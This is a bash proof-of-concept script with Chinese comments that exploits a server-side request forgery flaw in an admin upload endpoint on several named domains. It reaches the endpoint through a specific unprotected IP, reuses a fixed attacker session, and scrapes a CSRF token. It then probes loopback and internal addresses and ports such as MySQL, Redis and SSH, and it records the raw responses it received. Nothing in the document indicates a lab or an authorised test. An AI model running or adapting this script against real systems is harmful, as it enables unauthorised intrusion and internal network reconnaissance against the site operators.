#!/bin/bash
# b472x.com /admin/api/upload.php remote_url SSRF —— 半盲内网探测 PoC
# 判据固化：200→"缺少PK头"；失败→"远程抓取失败"；非法URL→"远程链接无效"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36'
H=b472x.com
IP=${1:-64.118.147.17}                    # 无前置 WAF 的副本节点
SID=${2:-attackerfixedsid12345678}        # 来自会话固定 finding#47

get_csrf(){
  curl -sSk --resolve "$H:443:$IP" -A "$UA" -b "PORTAL_SID=$SID" \
    "https://$H/admin/index.php?page=overview" \
  | grep -o "__CSRF__ = '[0-9a-f]*'" | grep -o "[0-9a-f]\{32\}"
}

probe(){
  local url="$1"
  local csrf; csrf=$(get_csrf)
  [ -z "$csrf" ] && { echo "[!] 会话失效/取不到 CSRF"; return 1; }
  printf '=== %s | ' "$url"
  curl -sSk --resolve "$H:443:$IP" -A "$UA" -m 70 \
    -b "PORTAL_SID=$SID" -H "X-CSRF-Token: $csrf" \
    -F 'mode=remote' -F "remote_url=$url" \
    "https://$H/admin/api/upload.php" \
    -w '\n__META__%{http_code} %{time_total}\n'
}

# 0) 基线：回环 80 必须命中（取到 2xx 才证明 SSRF 成立）
probe "http://127.0.0.1/"

# 1) 端口矩阵（本机 vs 跨主机）
#   http://127.0.0.1:3306/     -> 0.26s refused
#   http://64.118.147.24:3306/ -> 60s connect timeout（filtered）
#   http://127.0.0.1:6379/  http://127.0.0.1:22/ ...

# 2) 内网/回环网关（返回 nginx 502 正文，约 108s，证明真实到达）
#   http://172.17.0.1/  http://10.0.0.1/  http://127.0.0.2/

# 3) 跨 vhost / 绕 origin 公网过滤（200 即取回成功）
#   http://b472x.com/admin/login.php
#   http://bzw65.cc/admin/login.php
#   https://b472x.com/          # 443 同样可用
#   http://c5989.com/  http://bv637.com/

# ---- 实测原始回显 ----
# === http-80 | http://127.0.0.1/
# {"code":400,"msg":"文件不是有效的 APK（缺少 PK 头）","data":null}
# __META__400 0.259752
# === http-3306 | http://127.0.0.1:3306/
# {"code":400,"msg":"远程抓取失败，请确认链接可直连","data":null}
# __META__400 0.263339
# === https-443 | https://127.0.0.1/
# {"code":400,"msg":"文件不是有效的 APK（缺少 PK 头）","data":null}
# __META__400 0.271262
# === http://172.17.0.1/
# <html><head><title>502 Bad Gateway</title></head> ... <center>nginx</center>
# __META__502 108.291201